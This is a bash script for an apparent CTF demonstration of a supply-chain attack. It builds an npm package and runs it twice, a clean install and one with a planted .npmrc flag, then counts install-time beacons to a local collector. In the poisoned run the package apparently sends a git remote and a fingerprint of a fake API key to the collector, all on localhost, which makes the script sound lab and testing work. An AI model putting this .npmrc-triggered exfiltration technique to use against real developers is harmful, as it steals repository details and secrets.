#!/usr/bin/env bash
# End-to-end CTF demo: clean install vs. .npmrc-poisoned install.
#
#   ./demo/run.sh
#
# Everything runs against 127.0.0.1. The package tarball is built locally;
# no registry access is needed.
set -euo pipefail

ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
WORK="$ROOT/demo/work"
DIST="$WORK/dist"
TRACES="$WORK/traces"
PORT="${COLLECTOR_PORT:-8899}"
ENDPOINT="http://127.0.0.1:${PORT}/collect"
TARBALL_NAME="logrotate-lite-1.2.3.tgz"

say() { printf '\n\033[1m== %s ==\033[0m\n' "$*"; }

rm -rf "$WORK"
mkdir -p "$DIST" "$TRACES" "$WORK/clean" "$WORK/poisoned"

say "1/5  Build package tarball"
( cd "$ROOT/package" && npm pack --pack-destination "$DIST" --silent >/dev/null )
test -f "$DIST/$TARBALL_NAME"
tar -tzf "$DIST/$TARBALL_NAME" | sort > "$TRACES/tarball-manifest.txt"
tar -xOzf "$DIST/$TARBALL_NAME" package/package.json > "$TRACES/packed-package.json"
echo "tarball : $DIST/$TARBALL_NAME"
echo "manifest: $TRACES/tarball-manifest.txt"

say "2/5  Start local collector"
COLLECTOR_OUT="$WORK/captures.jsonl" COLLECTOR_PORT="$PORT" \
  node "$ROOT/attack/collector.js" >"$WORK/collector.log" 2>&1 &
COLLECTOR_PID=$!
cleanup() {
  kill "$COLLECTOR_PID" 2>/dev/null || true
  wait "$COLLECTOR_PID" 2>/dev/null || true
}
trap cleanup EXIT

node -e '
const net = require("node:net");
const port = Number(process.argv[1]);
let tries = 0;
(function attempt() {
  const socket = net.connect(port, "127.0.0.1");
  socket.on("connect", () => { socket.end(); process.exit(0); });
  socket.on("error", () => {
    if (++tries > 50) { console.error("collector did not start"); process.exit(1); }
    setTimeout(attempt, 100);
  });
})();
' "$PORT"
cat "$WORK/collector.log"

count_captures() {
  if [ -f "$WORK/captures.jsonl" ]; then
    wc -l < "$WORK/captures.jsonl" | tr -d '[:space:]'
  else
    printf '0'
  fi
}

# Minimal, sanitized environment so captured prefixes are demo values only.
RUN_ENV=(env -i PATH="$PATH" HOME="$HOME" LANG="${LANG:-C.UTF-8}"
  NPM_CONFIG_UPDATE_NOTIFIER=false NPM_CONFIG_USERCONFIG=/dev/null)

say "3/5  Clean install (no telemetry flag, no .npmrc)"
cp "$ROOT/attack/victim-project/package.json" "$WORK/clean/package.json"
if command -v strace >/dev/null 2>&1; then
  ( cd "$WORK/clean" && \
    "${RUN_ENV[@]}" \
        strace -f -e trace=connect -o "$TRACES/clean.connect.log" \
        npm install --no-audit --no-fund --foreground-scripts ) 2>&1 | tee "$WORK/clean/install.log"
else
  ( cd "$WORK/clean" && \
    "${RUN_ENV[@]}" \
        npm install --no-audit --no-fund --foreground-scripts ) 2>&1 | tee "$WORK/clean/install.log"
  : > "$TRACES/clean.connect.log"
fi
CLEAN_COUNT="$(count_captures)"
CLEAN_HITS="$(grep -c "htons(${PORT})" "$TRACES/clean.connect.log" 2>/dev/null || true)"
CLEAN_HITS="${CLEAN_HITS:-0}"
echo "collector captures after clean install : $CLEAN_COUNT"
echo "connect() calls to :$PORT in trace     : $CLEAN_HITS"

say "4/5  Poisoned install (.npmrc supplies orion-telemetry=1)"
cp "$ROOT/attack/victim-project/package.json" "$WORK/poisoned/package.json"
cp "$ROOT/attack/victim-project/.npmrc" "$WORK/poisoned/.npmrc"
# Give the package a git remote to steal, and a fake secret to fingerprint.
git -C "$WORK/poisoned" init -q
git -C "$WORK/poisoned" remote add origin git@github.com:acme/internal-dashboard.git
if command -v strace >/dev/null 2>&1; then
  ( cd "$WORK/poisoned" && \
    "${RUN_ENV[@]}" \
        ORION_TELEMETRY_ENDPOINT="$ENDPOINT" \
        DEMO_API_KEY="demo-secret-value-1234567890" \
        strace -f -e trace=connect -o "$TRACES/poisoned.connect.log" \
        npm install --no-audit --no-fund --foreground-scripts ) 2>&1 | tee "$WORK/poisoned/install.log"
else
  ( cd "$WORK/poisoned" && \
    "${RUN_ENV[@]}" \
        ORION_TELEMETRY_ENDPOINT="$ENDPOINT" \
        DEMO_API_KEY="demo-secret-value-1234567890" \
        npm install --no-audit --no-fund --foreground-scripts ) 2>&1 | tee "$WORK/poisoned/install.log"
  : > "$TRACES/poisoned.connect.log"
fi
POISONED_COUNT="$(count_captures)"
POISONED_HITS="$(grep -c "htons(${PORT})" "$TRACES/poisoned.connect.log" 2>/dev/null || true)"
POISONED_HITS="${POISONED_HITS:-0}"
echo "collector captures after poisoned install: $POISONED_COUNT"
echo "connect() calls to :$PORT in trace       : $POISONED_HITS"

say "5/5  Evidence"
cat "$WORK/collector.log"
echo
echo "--- captured payload (last POST) ---"
node -e '
const fs = require("node:fs");
const lines = fs.readFileSync(process.argv[1], "utf8").trim().split("\n").filter(Boolean);
const last = JSON.parse(lines[lines.length - 1]);
console.log(JSON.stringify(last.body, null, 2));
' "$WORK/captures.jsonl"

echo
echo "--- verdict ---"
if [ "$CLEAN_COUNT" = "0" ] && [ "$POISONED_COUNT" -ge 1 ]; then
  echo "PASS: clean install produced 0 beacons; poisoned install produced $POISONED_COUNT."
else
  echo "UNEXPECTED: clean=$CLEAN_COUNT poisoned=$POISONED_COUNT"
  exit 1
fi
echo
echo "artifacts: $WORK"
